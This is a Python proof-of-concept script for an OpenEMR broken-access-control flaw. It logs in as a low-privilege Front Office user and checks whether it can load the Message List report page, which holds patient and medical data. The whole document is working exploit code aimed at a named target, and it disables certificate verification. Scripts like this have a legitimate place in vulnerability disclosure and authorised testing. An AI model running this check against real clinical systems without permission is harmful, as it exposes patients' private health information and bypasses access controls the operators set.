#!/usr/bin/env python3
"""CVE-2026-25127 — OpenEMR Message List report broken access control. Read/confirm-only.
Low-priv (Front Office) reaches interface/reports/message_list.php (patients/med report)
instead of a denial. Interface matches run_poc.py."""
import argparse, sys
import requests
requests.packages.urllib3.disable_warnings()
def login(s,b,u,p,site):
    r=s.post(f"{b}/interface/main/main_screen.php?auth=login&site={site}",
        data={"new_login_session_management":"1","authProvider":"Default","authUser":u,"clearPass":p,"languageChoice":"1"},
        allow_redirects=False,timeout=30,verify=False)
    return r.status_code in(302,303) and "token_main" in r.headers.get("Location","")
def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("--target",required=True);ap.add_argument("--user",default="lowpriv")
    ap.add_argument("--password",default="");ap.add_argument("--site",default="default");ap.add_argument("--probe-file",default="")
    a=ap.parse_args();b=a.target.rstrip("/");s=requests.Session()
    if not login(s,b,a.user,a.password,a.site): print("[-] Auth failed",file=sys.stderr);sys.exit(2)
    print(f"[+] Authenticated as low-priv {a.user}")
    try: r=s.get(f"{b}/interface/reports/message_list.php",params={"site":a.site},timeout=30,verify=False)
    except requests.RequestException as e: print(f"[!] {e}",file=sys.stderr);sys.exit(3)
    body=r.text or ""; denied=any(m.lower() in body.lower() for m in ["not authorized","access denied","unauthorized","login_screen.php"])
    if r.status_code==200 and "message list" in body.lower() and not denied:
        print(f"[+] CONFIRMED: low-priv reached Message List report (HTTP 200, {len(body)}B, no denial).");sys.exit(0)
    print(f"[-] Not confirmed (HTTP {r.status_code}, denied={denied}).");sys.exit(2)
if __name__=="__main__": main()
